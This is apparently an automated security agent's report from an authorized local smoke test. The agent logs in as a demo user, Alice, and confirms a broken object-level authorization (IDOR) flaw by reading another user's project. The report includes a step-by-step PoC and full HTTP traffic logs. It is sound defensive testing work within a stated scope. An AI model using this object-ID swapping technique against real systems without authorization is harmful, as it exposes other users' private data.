# Task #3 — Report

- **Objective:** Local smoke test #3: determine whether Alice can read Bob’s project and save an evidence-backed conclusion.
- **Description:** Authorized, owned training fixture. Only target http://127.0.0.1:8890/ and its paths; no other hosts or ports are in scope. GET / publishes demo credentials and project examples; /docs provides the API description. Use HTTP tools only. Log in as Alice, establish her identity via /api/me and her own project as a baseline, then test cross-user project access with the same Alice session. Compare unauthenticated access as a control. Do not brute-force, fuzz, modify data or use shell commands. If an issue is observed, save one confirmed finding with the recorded traffic evidence references, prove the goal with that finding, and stop when the objective is met. If the test is negative, save the observed evidence and conclude honestly. This is a short local smoke test, not a broad scan.
- **Status:** achieved
- **Planner rounds:** 2
- **Coverage:** 5/5 in-scope assets (100.0%)
- **Findings:** 1 · **Facts:** 1 · **Assets:** 5

## Objectives

- [x] Save an evidence-backed conclusion on whether Alice can read Bob's project on http://127.0.0.1:8890/, recorded as one confirmed finding with traffic evidence references if cross-user access is observed, or as negative observed evidence if access is denied. _(class: Broken Object Level Authorization (IDOR))_

## Findings

### #19 — IDOR: Alice's session can read Bob's project via GET /api/projects/{project_id}

- **Severity:** high
- **State:** confirmed
- **From intent:** On http://127.0.0.1:8890/, discover demo credentials and API from / and /docs, log in as Alice, confirm identity via /api/me, baseline-read her own project, then using the same Alice session attempt to read Bob's project to test cross-user (IDOR) access, compare against an unauthenticated control, and record the outcome with traffic evidence references.

Root page (GET /) publishes demo accounts alice/alice-lab and bob/bob-lab plus project_examples [101,202]; /openapi.json documents POST /api/login, GET /api/me, GET /api/projects, GET /api/projects/{project_id}. Logged in as alice via POST /api/login {"username":"alice","password":"alice-lab"} -> 200 {"access_token":"alice-lab-session","token_type":"bearer","user_id":1}. GET /api/me with Bearer alice-lab-session -> {"id":1,"username":"alice","project_id":101}; GET /api/projects with the same token returned only her own [{"id":101,"owner_id":1}], and GET /api/projects/101 returned her baseline {"id":101,"owner_id":1,"title":"Alice project","note":"alice-owned local data"}. Using the identical Alice session, GET /api/projects/202 returned 200 with Bob's data: {"id":202,"owner_id":2,"title":"Bob private project","note":"DREAM_LOCAL_ACCESS_CONTROL_PROOF"} — owner_id 2 is not Alice, so the object-level authorization check is missing on /api/projects/{project_id}. Control: without the Authorization header, GET /api/projects/202 and GET /api/projects/101 both returned 401 {"detail":"Login required"}, confirming authentication is enforced but authorization is not, isolating the flaw to per-object ownership checks rather than anonymous exposure. No data was modified.

**PoC:**

```
1) POST /api/login {"username":"alice","password":"alice-lab"} -> 200 {"access_token":"alice-lab-session","user_id":1}
2) GET /api/me  Authorization: Bearer alice-lab-session -> {"id":1,"username":"alice","project_id":101}
3) GET /api/projects/101  (Alice token, baseline own object) -> 200 {"id":101,"owner_id":1,"title":"Alice project",...}
4) GET /api/projects/202  (same Alice token, Bob's object) -> 200 {"id":202,"owner_id":2,"title":"Bob private project","note":"DREAM_LOCAL_ACCESS_CONTROL_PROOF"}
5) Control: GET /api/projects/202 with no Authorization header -> 401 {"detail":"Login required"}
```

**Explicitly bound evidence (declared order):**
- Binding #1: baseline, traffic #4
Alice login issues access_token alice-lab-session (user_id 1)

```text
{
  "id": 4,
  "url": "http://127.0.0.1:8890/api/login",
  "method": "POST",
  "status": 200,
  "node_id": 18,
  "request": {
    "url": "http://127.0.0.1:8890/api/login",
    "body": "{\"username\":\"alice\",\"password\":\"alice-lab\"}",
    "method": "POST",
    "headers": {
      "host": "127.0.0.1:8890",
      "accept": "*/*",
      "connection": "keep-alive",
      "user-agent": "python-httpx/0.28.1",
      "content-type": "application/json",
      "content-length": "43",
      "accept-encoding": "gzip, deflate, zstd"
    }
  },
  "response": {
    "body": "{\"access_token\":\"alice-lab-session\",\"token_type\":\"bearer\",\"user_id\":1}",
    "status": 200,
    "headers": {
      "date": "Fri, 06 Nov 2026 04:26:23 GMT",
      "server": "uvicorn",
      "content-type": "application/json",
      "content-length": "70"
    }
  },
  "created_at": "2026-11-06 04:26:24.242200+00:00"
}
```

- Binding #2: baseline, traffic #5
GET /api/me confirms identity alice, project_id 101

```text
{
  "id": 5,
  "url": "http://127.0.0.1:8890/api/me",
  "method": "GET",
  "status": 200,
  "node_id": 18,
  "request": {
    "url": "http://127.0.0.1:8890/api/me",
    "body": "",
    "method": "GET",
    "headers": {
      "host": "127.0.0.1:8890",
      "accept": "*/*",
      "connection": "keep-alive",
      "user-agent": "python-httpx/0.28.1",
      "authorization": "Bearer alice-lab-session",
      "accept-encoding": "gzip, deflate, zstd"
    }
  },
  "response": {
    "body": "{\"id\":1,\"username\":\"alice\",\"project_id\":101}",
    "status": 200,
    "headers": {
      "date": "Fri, 06 Nov 2026 04:26:26 GMT",
      "server": "uvicorn",
      "content-type": "application/json",
      "content-length": "44"
    }
  },
  "created_at": "2026-11-06 04:26:27.441938+00:00"
}
```

- Binding #3: baseline, traffic #6
GET /api/projects returns only Alice's own project 101

```text
{
  "id": 6,
  "url": "http://127.0.0.1:8890/api/projects",
  "method": "GET",
  "status": 200,
  "node_id": 18,
  "request": {
    "url": "http://127.0.0.1:8890/api/projects",
    "body": "",
    "method": "GET",
    "headers": {
      "host": "127.0.0.1:8890",
      "accept": "*/*",
      "connection": "keep-alive",
      "user-agent": "python-httpx/0.28.1",
      "authorization": "Bearer alice-lab-session",
      "accept-encoding": "gzip, deflate, zstd"
    }
  },
  "response": {
    "body": "[{\"id\":101,\"owner_id\":1}]",
    "status": 200,
    "headers": {
      "date": "Fri, 06 Nov 2026 04:26:26 GMT",
      "server": "uvicorn",
      "content-type": "application/json",
      "content-length": "25"
    }
  },
  "created_at": "2026-11-06 04:26:27.448618+00:00"
}
```

- Binding #4: baseline, traffic #9
Alice reads her own project 101 (owner_id 1)

```text
{
  "id": 9,
  "url": "http://127.0.0.1:8890/api/projects/101",
  "method": "GET",
  "status": 200,
  "node_id": 18,
  "request": {
    "url": "http://127.0.0.1:8890/api/projects/101",
    "body": "",
    "method": "GET",
    "headers": {
      "host": "127.0.0.1:8890",
      "accept": "*/*",
      "connection": "keep-alive",
      "user-agent": "python-httpx/0.28.1",
      "authorization": "Bearer alice-lab-session",
      "accept-encoding": "gzip, deflate, zstd"
    }
  },
  "response": {
    "body": "{\"id\":101,\"owner_id\":1,\"title\":\"Alice project\",\"note\":\"alice-owned local data\"}",
    "status": 200,
    "headers": {
      "date": "Fri, 06 Nov 2026 04:26:30 GMT",
      "server": "uvicorn",
      "content-type": "application/json",
      "content-length": "79"
    }
  },
  "created_at": "2026-11-06 04:26:31.543508+00:00"
}
```

- Binding #5: proof, traffic #11
Alice's token reads Bob's project 202 (owner_id 2) — proof of cross-user access

```text
{
  "id": 11,
  "url": "http://127.0.0.1:8890/api/projects/202",
  "method": "GET",
  "status": 200,
  "node_id": 18,
  "request": {
    "url": "http://127.0.0.1:8890/api/projects/202",
    "body": "",
    "method": "GET",
    "headers": {
      "host": "127.0.0.1:8890",
      "accept": "*/*",
      "connection": "keep-alive",
      "user-agent": "python-httpx/0.28.1",
      "authorization": "Bearer alice-lab-session",
      "accept-encoding": "gzip, deflate, zstd"
    }
  },
  "response": {
    "body": "{\"id\":202,\"owner_id\":2,\"title\":\"Bob private project\",\"note\":\"DREAM_LOCAL_ACCESS_CONTROL_PROOF\"}",
    "status": 200,
    "headers": {
      "date": "Fri, 06 Nov 2026 04:26:30 GMT",
      "server": "uvicorn",
      "content-type": "application/json",
      "content-length": "95"
    }
  },
  "created_at": "2026-11-06 04:26:31.556836+00:00"
}
```

- Binding #6: verification, traffic #7
Unauthenticated control to /api/projects/202 returns 401 Login required

```text
{
  "id": 7,
  "url": "http://127.0.0.1:8890/api/projects/202",
  "method": "GET",
  "status": 401,
  "node_id": 18,
  "request": {
    "url": "http://127.0.0.1:8890/api/projects/202",
    "body": "",
    "method": "GET",
    "headers": {
      "host": "127.0.0.1:8890",
      "accept": "*/*",
      "connection": "keep-alive",
      "user-agent": "python-httpx/0.28.1",
      "accept-encoding": "gzip, deflate, zstd"
    }
  },
  "response": {
    "body": "{\"detail\":\"Login required\"}",
    "status": 401,
    "headers": {
      "date": "Fri, 06 Nov 2026 04:26:26 GMT",
      "server": "uvicorn",
      "content-type": "application/json",
      "content-length": "27"
    }
  },
  "created_at": "2026-11-06 04:26:27.456674+00:00"
}
```

- Binding #7: verification, traffic #8
Unauthenticated control to /api/projects/101 returns 401, isolating missing object-level authz

```text
{
  "id": 8,
  "url": "http://127.0.0.1:8890/api/projects/101",
  "method": "GET",
  "status": 401,
  "node_id": 18,
  "request": {
    "url": "http://127.0.0.1:8890/api/projects/101",
    "body": "",
    "method": "GET",
    "headers": {
      "host": "127.0.0.1:8890",
      "accept": "*/*",
      "connection": "keep-alive",
      "user-agent": "python-httpx/0.28.1",
      "accept-encoding": "gzip, deflate, zstd"
    }
  },
  "response": {
    "body": "{\"detail\":\"Login required\"}",
    "status": 401,
    "headers": {
      "date": "Fri, 06 Nov 2026 04:26:30 GMT",
      "server": "uvicorn",
      "content-type": "application/json",
      "content-length": "27"
    }
  },
  "created_at": "2026-11-06 04:26:31.528240+00:00"
}
```



## Facts

- **#20** (observed) Logged in as Alice with the demo credentials published at / (token alice-lab-session), confirmed identity and her own project 101 via /api/me and /api/projects/101, then read Bob's project 202 (owner_id 2) with the same session while unauthenticated controls returned 401, confirming an IDOR on /api/projects/{project_id} (finding #19).

## Assets

### service (1)
- `http://127.0.0.1:8890/|` · parent: 127.0.0.1

### endpoint (4)
- `http://127.0.0.1:8890/api/login|post` · parent: http://127.0.0.1:8890|
- `http://127.0.0.1:8890/api/me|get` · parent: http://127.0.0.1:8890|
- `http://127.0.0.1:8890/api/projects|get` · parent: http://127.0.0.1:8890|
- `http://127.0.0.1:8890/api/projects/{project_id}|get` · parent: http://127.0.0.1:8890|

